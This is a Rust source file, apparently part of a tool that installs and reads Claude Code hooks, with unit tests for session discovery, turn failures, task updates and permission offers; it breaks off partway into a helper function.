fn installed() -> Option<Vec<u32>> {
    #[cfg(test)]
    return crate::adapters::env(TEST_VERSION).and_then(|v| version(&v));
    #[cfg(not(test))]
    {
        static HERE: std::sync::OnceLock<Option<Vec<u32>>> = std::sync::OnceLock::new();
        HERE.get_or_init(|| {
            let program = crate::adapters::row_says(HARNESS, airband_core::catalog::ToolKey::Program);
            let out = airband_io::child::command(&program).arg("--version").env(crate::vars::INTERNAL, "1").stdin(std::process::Stdio::null()).stderr(std::process::Stdio::null()).output().ok().filter(|o| o.status.success())?;
            version(&String::from_utf8_lossy(&out.stdout))
        })
        .clone()
    }
}

/// Its hooks, in its own settings file: those its row says came in a later Claude Code (`hooks_since`) only
/// when the one here is that version or newer. An older one may not take a settings file naming a hook it
/// does not know, and one whose version cannot be read is taken to be older.
fn hooks_file() -> Option<crate::adapters::hooks::File> {
    let since = crate::adapters::tool_row(HARNESS).and_then(|t| t.said(crate::adapters::tools::claude_code::Row::HooksSince)).and_then(Value::as_object);
    let here = installed();
    let known = |on: &&crate::adapters::hooks::On| match since.and_then(|s| s.get(on.event)).and_then(Value::as_str) {
        None => true,
        Some(first) => version(first).zip(here.as_ref()).is_some_and(|(first, here)| *here >= first),
    };
    let events = crate::adapters::hooks::wanted(HOOKS).into_iter().filter(known).collect();
    Some(crate::adapters::hooks::File { name: HARNESS, path: claude_home().join(crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::HooksFile)), events, shape: crate::adapters::hooks::Shape::Common, shell: shell(here.as_deref()) })
}

/// The first Claude Code that starts a hook's program itself, given its arguments (`"args"`), with no shell.
const DIRECT_SINCE: [u32; 3] = [2, 1, 139];

/// What its hooks are run in. On Windows its shell is Git Bash, or PowerShell where Git Bash is not
/// installed, and PowerShell does not run a program named in quotes; so there, and so that no shell is started
/// for each hook, one that can start the program itself is asked to. An older one, or one whose version cannot
/// be read, would run the program alone with none of its arguments, so it is given a command for its shell
/// (Git Bash, or cmd.exe before 2.1.47), which runs a program named in double quotes.
fn shell(here: Option<&[u32]>) -> crate::adapters::hooks::Shell {
    if cfg!(windows) && here.is_some_and(|v| v >= DIRECT_SINCE.as_slice()) { crate::adapters::hooks::Shell::Direct } else { crate::adapters::hooks::Shell::Own }
}

/// The setting in its settings file that lets messages from outside a session in (`"accept"`), and the first
/// Claude Code that holds them otherwise.
const INBOUND: &str = "crossSessionInbound";
const INBOUND_HELD_SINCE: [u32; 3] = [2, 1, 331];

/// What he is told to set, while his settings file does not let messages from outside a session in.
fn advice() -> Option<String> {
    let path = claude_home().join(crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::HooksFile));
    let settings: Value = airband_io::files::read_text(&path).ok().flatten().and_then(|text| serde_json::from_str(&text).ok()).unwrap_or_default();
    inbound_advice(&settings, installed().as_deref(), &path)
}

/// The same, from his settings and the Claude Code here (`None` when its version cannot be read, which is
/// taken to be a new one). Since 2.1.331 a session that runs without permission prompts holds a message from
/// outside it, his words from the phone among them, until he approves it at the computer, and drops it after
/// five minutes; `"crossSessionInbound": "accept"` lets them in. It also lets any session message another without
/// asking, so it is his to set, never set for him.
fn inbound_advice(settings: &Value, here: Option<&[u32]>, path: &std::path::Path) -> Option<String> {
    if settings[INBOUND] == "accept" || here.is_some_and(|v| v < INBOUND_HELD_SINCE.as_slice()) {
        return None;
    }
    Some(format!(
        "  Claude Code sessions that run without permission prompts hold what you say from your phone until you approve it at the computer. To let it through, add \"{INBOUND}\": \"accept\" to {}. It also lets any Claude Code session here message another without asking you. More: https://airband.dev/help",
        path.display()
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn an_override_or_a_terminal_cannot_use_a_saved_account_grant() {
        use crate::adapters::test_env;
        let print = ["claude", "-p", "--resume", "one"].map(String::from);
        let terminal = ["claude", "--resume", "one"].map(String::from);
        test_env::clear();
        assert!(account_resume("claude-held", &terminal, "one").is_none());
        assert!(account_resume("claude-held", &print, "two").is_none());
        assert!(account_resume("other", &print, "one").is_none());
        test_env::set("ANTHROPIC_API_KEY", "fake");
        assert!(account_resume("claude-held", &print, "one").is_none());
        test_env::clear();
        assert!(account_resume("claude-held", &print, "one").is_some());
    }

    /// Its own "don't ask again" offers, said in words; and his Always allow hands them back as what it keeps.
    #[test]
    fn its_offers_to_allow_from_now_on_are_said_and_handed_back_as_it_made_them() {
        let offers = json!([{ "type": "addRules", "rules": [{ "toolName": "Bash", "ruleContent": "npm test:*" }], "behavior": "allow", "destination": "localSettings" }]);
        assert_eq!(always(&offers).as_deref(), Some("`Bash(npm test:*)` in this project"));
        let more = json!([{ "type": "addDirectories", "directories": ["/x/data"], "destination": "session" }, { "type": "setMode", "mode": "acceptEdits", "destination": "session" }]);
        assert_eq!(always(&more).as_deref(), Some("access to `/x/data` for the rest of this session; edits without asking for the rest of this session"));
        // one these words cannot say is not offered at all, rather than offered as something else
        assert_eq!(always(&json!([{ "type": "addRules", "rules": [{ "toolName": "Bash" }], "behavior": "deny", "destination": "session" }])), None);
        assert_eq!(always(&json!([])), None);
        assert_eq!(always(&Value::Null), None);
        let yes: Value = serde_json::from_str(&crate::adapters::hooks::decision(true, "", false, Some(&offers))).unwrap();
        assert_eq!(yes["hookSpecificOutput"]["decision"], json!({ "behavior": "allow", "updatedPermissions": offers }));
        // never with a no
        let no: Value = serde_json::from_str(&crate::adapters::hooks::decision(false, "", false, Some(&offers))).unwrap();
        assert_eq!(no["hookSpecificOutput"]["decision"]["behavior"], "deny");
        assert!(no["hookSpecificOutput"]["decision"].get("updatedPermissions").is_none());
    }

    #[test]
    fn a_session_says_its_socket_with_the_scheme_and_on_windows_its_pipe_by_name() {
        assert_eq!(inbox_path("uds:/tmp/cc-socks/1.sock").as_deref(), Some("/tmp/cc-socks/1.sock"));
        let pipe = r"\\.\pipe\LOCAL\cc-msg-eb00ee214e8141132c8da568d659c434";
        assert_eq!(inbox_path(pipe).as_deref(), if cfg!(windows) { Some(pipe) } else { None }, "how Claude Code says it on Windows");
        assert_eq!(inbox_path("/tmp/cc-socks/1.sock"), None, "a path with no scheme is not taken for one");
    }

    /// A turn an error ended with its usage limit, as its transcript shows it him: those words are his, and the
    /// code says it is the account's.
    #[test]
    fn a_turn_its_usage_limit_ended_is_told_in_the_words_its_transcript_shows() {
        use airband_core::agent::TurnEnded;
        use airband_core::failure::{Failure, Resets};
        crate::adapters::test_env::clear();
        let folder = std::env::temp_dir().join(format!("airband-limit-{}", std::process::id()));
        std::fs::create_dir_all(&folder).unwrap();
        let transcript = folder.join("s1.jsonl");
        let lines = [
            json!({ "type": "user", "isSidechain": false, "message": { "role": "user", "content": "go on" } }),
            json!({ "type": "assistant", "isSidechain": false, "isApiErrorMessage": true, "message": { "model": "<synthetic>", "role": "assistant", "content": [{ "type": "text", "text": "Claude AI usage limit reached|1796569200" }] } }),
        ];
        std::fs::write(&transcript, lines.map(|l| l.to_string()).join("
") + "
").unwrap();
        let hook = json!({ "session_id": "s1", "cwd": "/x/shop", "transcript_path": transcript.display().to_string(), "hook_event_name": "StopFailure", "error": "rate_limit" });
        let said: Vec<Event> = events(&hook).into_iter().map(|e| e.event).collect();
        assert_eq!(said, vec![Event::Stopped { why: Some("Claude AI usage limit reached".into()), ended: Some(TurnEnded::Failed), failure: Some(Failure::UsageLimit), resets: Some(Resets::At(1_796_569_200)) }]);
        // the hook's own copy of its words is read the same way, when the transcript has none
        let copied = json!({ "session_id": "s1", "cwd": "/x/shop", "transcript_path": folder.join("none.jsonl").display().to_string(), "hook_event_name": "StopFailure", "error": "rate_limit", "last_assistant_message": "You've hit your limit · resets 3pm (Europe/London)" });
        let said: Vec<Event> = events(&copied).into_iter().map(|e| e.event).collect();
        assert!(matches!(&said[..], [Event::Stopped { resets: Some(Resets::Said(at)), .. }] if at == "3pm"), "{said:?}");
        // the code Claude Code wrote with the words is read too, for a turn that ended with no hook
        let coded = json!({ "type": "assistant", "isApiErrorMessage": true, "error": "authentication_failed", "message": { "content": [{ "type": "text", "text": "Please run /login" }] } });
        assert_eq!(transcript::failed_in(&format!("{coded}
")), crate::adapters::Failed { failure: Some(Failure::SignIn), words: Some("Please run /login".into()), resets: None });
        // a turn that ended any other way says nothing of a failure
        let said = json!({ "type": "assistant", "message": { "stop_reason": "end_turn", "content": [{ "type": "text", "text": "Done." }] } });
        assert_eq!(transcript::failed_in(&format!("{coded}
{said}
")), crate::adapters::Failed::default());
        let _ = std::fs::remove_dir_all(folder);
    }

    /// A turn an error or he ended, as Claude Code 2.1.335 sends its hooks for them in place of `Stop`.
    #[test]
    fn a_turn_an_error_or_he_ended_is_over_and_says_how() {
        use airband_core::agent::TurnEnded;
        use airband_core::failure::Failure;
        crate::adapters::test_env::clear();
        let hook = |more: Value| {
            let mut h = json!({ "session_id": "s1", "cwd": "/x/shop", "transcript_path": "/x/s1.jsonl", "permission_mode": "default" });
            h.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
            events(&h).into_iter().map(|e| e.event).collect::<Vec<_>>()
        };
        let failed = hook(json!({ "hook_event_name": "StopFailure", "error": "rate_limit", "error_details": "Too many requests." }));
        assert_eq!(failed, vec![Event::Stopped { why: Some("Too many requests.".into()), ended: Some(TurnEnded::Failed), failure: Some(Failure::UsageLimit), resets: None }]);
        // a code and no details: which failure it was is said all the same, by the code
        for (code, failure) in [("rate_limit", Failure::UsageLimit), ("authentication_failed", Failure::SignIn), ("billing_error", Failure::Billing), ("server_error", Failure::Service), ("unknown", Failure::Unknown)] {
            assert_eq!(hook(json!({ "hook_event_name": "StopFailure", "error": code })), vec![Event::Stopped { why: None, ended: Some(TurnEnded::Failed), failure: Some(failure), resets: None }], "{code}");
        }
        // the words it showed him come before its details, and a code it adds later is nothing known
        let shown = hook(json!({ "hook_event_name": "StopFailure", "error": "something_new", "error_details": "429", "last_assistant_message": "API Error: Rate limit reached" }));
        assert_eq!(shown, vec![Event::Stopped { why: Some("API Error: Rate limit reached".into()), ended: Some(TurnEnded::Failed), failure: None, resets: None }]);
        let stopped = hook(json!({ "hook_event_name": "Interrupt", "source": "user", "reason": "stop", "via": "terminal" }));
        assert_eq!(stopped, vec![Event::Stopped { why: None, ended: Some(TurnEnded::Interrupted), failure: None, resets: None }]);
        // both are installed
        let installed: Vec<&str> = HOOKS.iter().map(|(_, on)| on.event).collect();
        assert!(installed.contains(&"StopFailure") && installed.contains(&"Interrupt") && installed.contains(&"SubagentStop"), "{installed:?}");
    }

    /// The hooks a later Claude Code brought are put in its settings only when the one here is that new: an older
    /// one may refuse a settings file that names a hook it does not know.
    #[test]
    fn hooks_newer_than_the_claude_code_here_are_not_put_in_its_settings() {
        let with = |v: Option<&str>| {
            crate::adapters::test_env::clear();
            if let Some(v) = v {
                crate::adapters::test_env::set(TEST_VERSION, v);
            }
            hooks_file().unwrap().events.iter().map(|on| on.event).collect::<Vec<_>>()
        };
        let newer = ["StopFailure", "Interrupt"];
        for (here, has) in [(Some("2.1.335 (Claude Code)"), true), (Some("2.2.0"), true), (Some("2.1.334 (Claude Code)"), false), (Some("1.9.999"), false), (Some("unknown"), false), (None, false)] {
            let events = with(here);
            assert!(events.contains(&"Stop") && events.contains(&"SubagentStop"), "{here:?}: {events:?}");
            assert_eq!(newer.iter().all(|e| events.contains(e)), has, "{here:?}: {events:?}");
            assert_eq!(newer.iter().any(|e| events.contains(e)), has, "{here:?}: {events:?}");
        }
        assert_eq!(version("2.1.335 (Claude Code)"), Some(vec![2, 1, 335]));
        assert_eq!(version("v2"), None);
    }

    #[test]
    fn on_windows_a_claude_code_that_can_start_a_hooks_program_itself_is_asked_to_and_any_other_runs_it_in_its_shell() {
        use crate::adapters::hooks::Shell;
        let direct = if cfg!(windows) { Shell::Direct } else { Shell::Own };
        assert_eq!(shell(Some(&[2, 1, 139])), direct);
        assert_eq!(shell(Some(&[2, 1, 337])), direct);
        assert_eq!(shell(Some(&[2, 1, 138])), Shell::Own);
        assert_eq!(shell(None), Shell::Own);
    }

    /// Helpers it set going in the background, as Claude Code 2.1.335 lists them in `background_tasks`: a turn
    /// that ends with some running tells how many, and each that finishes tells how many are left. A command or a
    /// watcher left running is not one: it can run as long as the session.
    #[test]
    fn helpers_still_running_as_a_turn_ends_are_counted_until_the_last_finishes() {
        crate::adapters::test_env::clear();
        let task = |id: &str, kind: &str| json!({ "id": id, "type": kind, "status": "running", "description": "x" });
        let hook = |more: Value| {
            let mut h = json!({ "session_id": "s1", "cwd": "/x/shop", "transcript_path": "/x/s1.jsonl" });
            h.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
            events(&h).into_iter().map(|e| e.event).filter(|e| matches!(e, Event::Helpers { .. })).collect::<Vec<_>>()
        };
        let two = json!([task("a1", "subagent"), task("a2", "subagent"), task("b1", "shell"), task("m1", "monitor")]);
        assert_eq!(hook(json!({ "hook_event_name": "Stop", "stop_hook_active": false, "last_assistant_message": "Two helpers are on it.", "background_tasks": two })), vec![Event::Helpers { running: 2 }]);
        // the one that finished may still be listed: it is not counted
        let one_left = json!([task("a1", "subagent"), task("a2", "subagent")]);
        assert_eq!(hook(json!({ "hook_event_name": "SubagentStop", "agent_id": "a1", "agent_type": "general-purpose", "agent_transcript_path": "", "stop_hook_active": false, "background_tasks": one_left })), vec![Event::Helpers { running: 1 }]);
        assert_eq!(hook(json!({ "hook_event_name": "SubagentStop", "agent_id": "a2", "agent_type": "general-purpose", "agent_transcript_path": "", "stop_hook_active": false, "background_tasks": [task("a2", "subagent")] })), vec![Event::Helpers { running: 0 }]);
        // an older Claude Code that does not list them says nothing of them
        assert_eq!(hook(json!({ "hook_event_name": "Stop", "stop_hook_active": false, "last_assistant_message": "Done." })), vec![]);
    }

    /// Its task tools' PostToolUse hooks, as Claude Code 2.1 sends them (inputs and answers as it gave them):
    /// what each says of the list.
    #[test]
    fn its_task_tools_tell_the_list_as_it_changes_and_a_call_that_did_not_take_tells_nothing() {
        use airband_core::agent::{Task, TaskChange, TaskStatus};
        crate::adapters::test_env::clear();
        let ran = |tool: &str, input: Value, answer: Value| events(&json!({ "session_id": "s1", "cwd": "/x/shop", "hook_event_name": "PostToolUse", "tool_name": tool, "tool_input": input, "tool_response": answer, "tool_use_id": "toolu_1" }));
        let change = |got: Vec<AgentEvent>| match got.as_slice() {
            [one] => match &one.event { Event::Tasks { change } => Some(change.clone()), _ => None },
            _ => None,
        };
        let task = |id: &str, title: &str, status| Task { id: id.into(), title: title.into(), status };
        assert_eq!(change(ran("TaskCreate", json!({ "subject": "write a", "description": "write a" }), json!({ "task": { "id": "1", "subject": "write a", "description": "write a" } }))), Some(TaskChange::Added { task: task("1", "write a", TaskStatus::Todo) }));
        assert_eq!(change(ran("TaskUpdate", json!({ "taskId": "1", "status": "completed" }), json!({ "success": true, "taskId": "1", "updatedFields": ["status"], "statusChange": { "from": "pending", "to": "completed" } }))), Some(TaskChange::Changed { id: "1".into(), title: None, status: Some(TaskStatus::Done) }));
        assert_eq!(change(ran("TaskUpdate", json!({ "taskId": "2", "status": "in_progress" }), json!({ "success": true, "taskId": "2" }))), Some(TaskChange::Changed { id: "2".into(), title: None, status: Some(TaskStatus::Active) }));
        assert_eq!(change(ran("TaskUpdate", json!({ "taskId": "2", "subject": "write bee" }), json!({ "success": true, "taskId": "2", "updatedFields": ["subject"] }))), Some(TaskChange::Changed { id: "2".into(), title: Some("write bee".into()), status: None }));
        assert_eq!(change(ran("TaskUpdate", json!({ "taskId": "1", "status": "deleted" }), json!({ "success": true, "taskId": "1", "updatedFields": ["deleted"] }))), Some(TaskChange::Removed { id: "1".into() }));
        assert_eq!(change(ran("TaskList", json!({}), json!({ "tasks": [{ "id": "2", "subject": "write bee", "status": "pending", "blockedBy": [] }] }))), Some(TaskChange::All { tasks: vec![task("2", "write bee", TaskStatus::Todo)] }));
        assert_eq!(change(ran("TodoWrite", json!({ "todos": [{ "content": "a", "status": "completed", "activeForm": "Doing a" }, { "content": "b", "status": "in_progress", "activeForm": "Doing b" }] }), json!({}))), Some(TaskChange::All { tasks: vec![task("1", "a", TaskStatus::Done), task("2", "b", TaskStatus::Active)] }));
        // one that did not take, one that changed only who owns it, and one of a shape it does not have: nothing
        assert!(ran("TaskUpdate", json!({ "taskId": "1", "status": "completed" }), json!({ "success": false, "error": "no such task" })).is_empty());
        assert!(ran("TaskUpdate", json!({ "taskId": "1", "owner": "helper" }), json!({ "success": true, "taskId": "1" })).is_empty());
        assert!(ran("TaskCreate", json!({ "subject": "a" }), json!({ "task": { "subject": "a" } })).is_empty());
        assert!(ran("TaskUpdate", json!({ "taskId": "1", "status": "someday" }), json!({ "success": true })).is_empty());
        // its hooks ask for them once they have run
        let after = after_tools();
        assert!(["TaskCreate", "TaskUpdate", "TaskList", "TodoWrite"].iter().all(|t| after.split('|').any(|a| a == *t)), "{after}");
    }

    #[test]
    fn a_remote_control_name_is_counted_in_characters_not_bytes() {
        let line = |name: &str| format!(r#"{{"type":"system","subtype":"local_command","commandRun":{{"command":"remote-control","args":"{name}"}}}}"#);
        let wide = "é".repeat(40);
        assert_eq!(remote_control_line(line(&wide).as_bytes()), Some(wide.clone()), "40 characters is 80 bytes");
        assert_eq!(remote_control_line(line(&"é".repeat(61)).as_bytes()), None);
    }

    #[test]
    fn a_relative_file_with_no_folder_is_left_out_never_looked_for_here() {
        let dir = std::env::temp_dir().join(format!("airband-sent-{}", crate::config::random_hex(4)));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.png"), b"x").unwrap();
        let hook = |cwd: Option<&str>| {
            let mut h: Value = serde_json::from_str(r#"{"tool_input":{"files":["a.png"]}}"#).unwrap();
            if let Some(cwd) = cwd {
                h["cwd"] = Value::String(cwd.into());
            }
            h
        };
        assert_eq!(files_sent(&hook(Some(dir.to_str().unwrap()))), [dir.join("a.png").display().to_string()]);
        assert!(files_sent(&hook(None)).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }
    use serde_json::json;

    #[test]
    fn a_moved_home_is_where_hooks_and_sessions_are_looked_for_as_the_accounts_look() {
        // the variable is the row's, the same one the accounts and a sign-in use
        assert_eq!(crate::adapters::row_says(HARNESS, airband_core::catalog::ToolKey::HomeEnv), "CLAUDE_CONFIG_DIR");
        assert_eq!(crate::adapters::home_given(HARNESS, Some("/elsewhere/claude".into())), std::path::PathBuf::from("/elsewhere/claude"));
        assert_eq!(crate::adapters::home_given(HARNESS, None), crate::config::home().join(".claude"));
    }

    /// Claude Code's Stop names no turn: the hook gives what it said the id the transcript has for that answer, so
    /// the tower, which may have read the same answer from the transcript already, takes it once. A Stop whose
    /// transcript is not there, or does not end with an answer yet, goes as it always did.
    #[test]
    fn a_stop_carries_the_id_its_transcript_has_for_the_answer() {
        crate::adapters::test_env::clear();
        let transcript = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("src/adapters/tools/claude_code/fixtures/turns");
        let stop = |fixture: &str| json!({ "session_id": "s1", "cwd": "/x/shop", "hook_event_name": "Stop", "last_assistant_message": "All 31 tests pass.", "transcript_path": transcript.join(fixture) });
        let turn_of = |hook: Value| events(&hook).into_iter().find_map(|e| match e.event { Event::Said { turn, .. } => Some(turn), _ => None }).unwrap();
        assert_eq!(turn_of(stop("said.jsonl")), Some("msg_01last".to_string()));
        assert_eq!(turn_of(stop("long-tool.jsonl")), None);
        assert_eq!(turn_of(stop("not-there.jsonl")), None);
    }

    /// A hook is read with the environment and home the test gives it, never this process's: run from inside one of
    /// his sessions (or under `claude -p`), nothing of that session's is read.
    #[test]
    fn a_hook_reads_only_the_environment_and_home_it_is_given() {
        crate::adapters::test_env::clear();
        let home = std::env::temp_dir().join(format!("airband-home-{}", crate::config::random_hex(6)));
        crate::config::tests_home::set(home.clone());
        assert_eq!(claude_home(), home.join(".claude"));
        let hook = json!({ "session_id": "s1", "cwd": "/x/shop", "hook_event_name": "Stop", "last_assistant_message": "Done." });
        let plain = agent_of(&hook).unwrap();
        assert_eq!((plain.pid, plain.name.as_deref(), plain.deliver.as_ref()), (None, None, None));
        // a session record under the given home names the session; nothing is read from his own
        std::fs::create_dir_all(home.join(".claude/sessions")).unwrap();
        std::fs::write(home.join(".claude/sessions/77.json"), json!({ "sessionId": "s1", "name": "shop", "nameSource": "user" }).to_string()).unwrap();
        crate::adapters::test_env::set(&crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::PidEnv), "77");
        assert_eq!(agent_of(&hook).unwrap().title.as_deref(), Some("shop"));
        // a one-off run, by what the test says, reports nothing
        crate::adapters::test_env::set(&crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::EntryEnv), &crate::adapters::row_says(HARNESS, crate::adapters::tools::claude_code::Row::HeadlessEntry));
        assert!(events(&hook).is_empty());
        crate::adapters::test_env::clear();
        assert_eq!(events(&hook).len(), 1);
        let _ = std::fs::remove_dir_all(home);
    }

    #[test]
    fn claude_code_stop_becomes_said() {
        let e = events(&json!({ "session_id": "s1", "cwd": "/x/shop", "hook_event_name": "Stop", "last_assistant_message": " Done. " })).remove(0);
        assert_eq!(e.agent.id, "s1");
        assert_eq!(e.event, Event::Said { text: "Done.".into(), kind: None, turn: None });
    }
    #[test]
    fn a_session_open_in_a_terminal_is_found_from_its_record_and_can_be_reached() {
        let claude = std::env::temp_dir().join(format!("airband-claude-{}", crate::config::random_hex(6)));
        let (sessions, project) = (claude.join("sessions"), claude.join("projects").join("-x-shop"));
        std::fs::create_dir_all(&sessions).unwrap();
        std::fs::create_dir_all(&project).unwrap();
        let record = |pid: u32, id: &str, more: Value| {
            let mut v = serde_json::json!({ "pid": pid, "sessionId": id, "cwd": "/x/shop", "procStart": format!("Sun Nov 22 10:00:{pid:02} 2026"), "kind": "interactive", "entrypoint": "cli", "messagingSocketPath": format!("/tmp/cc-socks/{pid}.sock"), "name": "shop-a1", "nameSource": "derived", "status": "idle" });
            v.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
            std::fs::write(sessions.join(format!("{pid}.json")), v.to_string()).unwrap();
        };
        record(11, "open-one", serde_json::json!({}));
        std::fs::write(sessions.join("11.abc.key"), serde_json::json!({ "peerToken": "tok-11", "procStart": "Sun  Nov 22 10:00:11 2026" }).to_string()).unwrap();
        std::fs::write(project.join("open-one.jsonl"), "{}\n").unwrap();
        // one he named, with a key file left by an earlier process of the same number
        record(12, "open-two", serde_json::json!({ "name": "shop removals", "nameSource": "user" }));
        std::fs::write(sessions.join("12.def.key"), serde_json::json!({ "peerToken": "stale", "procStart": "Sun Nov 22 09:00:12 2026" }).to_string()).unwrap();
        // not his to talk to: a one-off run, one whose process has gone, one with no way in
        record(13, "one-off", serde_json::json!({ "entrypoint": "sdk-cli" }));
        record(14, "gone", serde_json::json!({}));
        record(15, "no-way-in", serde_json::json!({ "messagingSocketPath": "" }));
        // one Claude Code rewrote shorter in place, leaving the old file's last byte after the object: still found;
        // and one cut short: no record
        record(16, "rewritten", serde_json::json!({}));
        let rewritten = sessions.join("16.json");
        std::fs::write(&rewritten, format!("{}}}", std::fs::read_to_string(&rewritten).unwrap())).unwrap();
        record(17, "cut-short", serde_json::json!({}));
        let cut = sessions.join("17.json");
        let whole = std::fs::read_to_string(&cut).unwrap();
        std::fs::write(&cut, &whole[..whole.len() / 2]).unwrap();
        // one he resumed in a second process while the first still runs, each named its own way: listed once, as
        // the one started last
        record(18, "resumed-twice", serde_json::json!({ "name": "shop", "nameSource": "user" }));
        record(19, "resumed-twice", serde_json::json!({ "name": "(again) shop", "nameSource": "user" }));
        // one he started in the background (`claude --bg`): his, reached the same way; a kind not listed is not
        record(20, "zz-background", serde_json::json!({ "kind": "bg" }));
        record(21, "some-later-kind", serde_json::json!({ "kind": "a-kind-from-later" }));
        let running = |named: &[(u32, sessions::Began)]| named.iter().filter(|(pid, began)| *pid != 14 && Some(*began) == crate::platform::lstart(&format!("Sun Nov 22 10:00:{pid:02} 2026")).map(sessions::Began::Seconds)).map(|(pid, _)| *pid).collect::<std::collections::HashSet<u32>>();
        let listing = open_in(&claude, &running).unwrap();
        // the one cut short is not read, and the look says it is not whole: nobody missing from it has ended
        assert!(!listing.whole);
        let mut open = listing.open;
        open.sort_by(|a, b| a.agent.id.cmp(&b.agent.id));
        let ids: Vec<&str> = open.iter().map(|o| o.agent.id.as_str()).collect();
        assert_eq!(ids, ["open-one", "open-two", "resumed-twice", "rewritten", "zz-background"]);
        assert_eq!(open[4].agent.deliver, Some(Deliver::Socket { path: "/tmp/cc-socks/20.sock".into(), token: None, replies: if cfg!(windows) { Some(claude.join("sessions").display().to_string()) } else { Some("/tmp/cc-socks".to_string()) } }));
        assert_eq!((open[2].agent.pid, open[2].agent.title.as_deref()), (Some(19), Some("(again) shop")));
        // where a session says what came of a message: beside its socket, or on Windows its folder of records
        let replies = || Some(if cfg!(windows) { claude.join("sessions").display().to_string() } else { "/tmp/cc-socks".to_string() });
        let one = &open[0].agent;
        assert_eq!((one.harness.as_str(), one.cwd.as_deref(), one.pid, one.title.as_deref()), ("claude-code", Some("/x/shop"), Some(11), None));
        assert_eq!(one.deliver, Some(Deliver::Socket { path: "/tmp/cc-socks/11.sock".into(), token: Some("tok-11".into()), replies: replies() }));
        assert_eq!(one.meta.get("transcript").and_then(Value::as_str), Some(project.join("open-one.jsonl").display().to_string().as_str()));
        let two = &open[1].agent;
        assert_eq!(two.title.as_deref(), Some("shop removals"));
        assert_eq!(two.deliver, Some(Deliver::Socket { path: "/tmp/cc-socks/12.sock".into(), token: None, replies: replies() }));
        // with no record kept at all, Claude Code cannot say what is open: nothing is signed off on that
        assert!(open_in(&claude.join("nowhere"), &running).is_none());
        let _ = std::fs::remove_dir_all(&claude);
    }

    #[test]
    fn where_claude_code_has_worked_is_read_from_the_newest_transcript_of_each_project() {
        let claude = std::env::temp_dir().join(format!("airband-claude-{}", crate::config::random_hex(6)));
        let line = |cwd: &str| format!("{}\n{}\n", serde_json::json!({ "type": "queue-operation" }), serde_json::json!({ "type": "user", "cwd": cwd }));
        for (project, file, cwd) in [("-x-shop", "a.jsonl", "/x/shop"), ("-x-shop", "b.jsonl", "/x/shop"), ("-x-garden", "c.jsonl", "/x/garden")] {
            std::fs::create_dir_all(claude.join("projects").join(project)).unwrap();
            std::fs::write(claude.join("projects").join(project).join(file), line(cwd)).unwrap();
        }
        // a project folder with no transcript in it says nothing
        std::fs::create_dir_all(claude.join("projects").join("-x-empty")).unwrap();
        let mut worked: Vec<String> = worked_in(&claude).into_iter().inspect(|w| assert!(w.at > 0)).map(|w| w.folder).collect();
        worked.sort();
        assert_eq!(worked, ["/x/garden", "/x/shop"]);
        let _ = std::fs::remove_dir_all(&claude);
    }

    #[test]
    fn he_is_told_to_let_messages_in_only_while_his_settings_hold_them() {
        let path = std::path::Path::new("/home/me/.claude/settings.json");
        let held = inbound_advice(&json!({ "model": "opus" }), Some(&[2, 1, 335]), path).unwrap();
        assert!(held.contains("\"crossSessionInbound\": \"accept\"") && held.contains("settings.json"), "{held}");
        // set: nothing to say
        assert_eq!(inbound_advice(&json!({ "crossSessionInbound": "accept" }), Some(&[2, 1, 335]), path), None);
        // set to anything else is not letting them in
        assert!(inbound_advice(&json!({ "crossSessionInbound": "ask" }), Some(&[2, 1, 335]), path).is_some());
        // a Claude Code older than the hold: nothing is held
        assert_eq!(inbound_advice(&json!({}), Some(&[2, 1, 330]), path), None);
        // one whose version cannot be read is taken to be new
        assert!(inbound_advice(&Value::Null, None, path).is_some());
    }

    #[test]
    fn claude_code_idle_notification_is_dropped() {
        // by the kind Claude Code says it is, whatever its words: the same words under another kind are passed on
        assert!(events(&json!({ "session_id": "s1", "hook_event_name": "Notification", "notification_type": "idle_prompt", "message": "Claude is waiting for your input" })).is_empty());
        let asks = events(&json!({ "session_id": "s1", "hook_event_name": "Notification", "notification_type": "agent_needs_input", "message": "Claude is waiting for your input" }));
        assert_eq!(asks[0].event, Event::Notice { text: "Claude is waiting for your input".into(), leave: false });
        // how it is getting on is not a question for him, whatever it says, and neither is a kind not listed
        for kind in ["computer_use_enter", "computer_use_exit", "auth_success", "agent_completed", "elicitation_complete", "plugin_notification", "a_kind_from_later"] {
            assert!(events(&json!({ "session_id": "s1", "hook_event_name": "Notification", "notification_type": kind, "message": "Claude is using your computer · press Esc to stop" })).is_empty(), "{kind}");
        }
        assert!(events(&json!({ "session_id": "s1", "hook_event_name": "Notification", "message": "no kind given" })).is_empty());
        let prompt = events(&json!({ "session_id": "s1", "hook_event_name": "Notification", "notification_type": "permission_prompt", "message": "Claude needs your permission" }));
        assert_eq!(prompt[0].event, Event::Notice { text: "Claude needs your permission".into(), leave: true });
        assert!(events(&json!({ "session_id": "s1", "hook_event_name": "Stop", "last_assistant_message": "" })).is_empty());
    }
    #[test]
    fn the_remote_control_name_is_read_only_from_his_own_command() {
        // as Claude Code writes it: the command and what he gave it are fields of the entry
        let ran = json!({ "type": "system", "subtype": "local_command", "content": "<local-command-stdout></local-command-stdout>", "commandRun": { "command": "remote-control", "args": "shop 2" } });
        assert_eq!(remote_control_line(ran.to_string().as_bytes()), Some("shop 2".into()));
        let bare = json!({ "type": "system", "subtype": "local_command", "commandRun": { "command": "remote-control", "args": "" } });
        assert_eq!(remote_control_line(bare.to_string().as_bytes()), None);
        // another command, and words that only quote this one, name nothing
        let other = json!({ "type": "system", "subtype": "local_command", "commandRun": { "command": "rename", "args": "shop 2" } });
        assert_eq!(remote_control_line(other.to_string().as_bytes()), None);
        let quoted = json!({ "type": "user", "message": { "content": "<command-name>/remote-control</command-name> <command-args>shop 9</command-args> \"commandRun\"" } });
        assert_eq!(remote_control_line(quoted.to_string().as_bytes()), None);
    }
    /// The watch on a hook's call, asked as the tower asks it: true while its prompt still waits.
    fn still_asking(hook: &Value) -> Option<impl Fn() -> bool + use<>> {
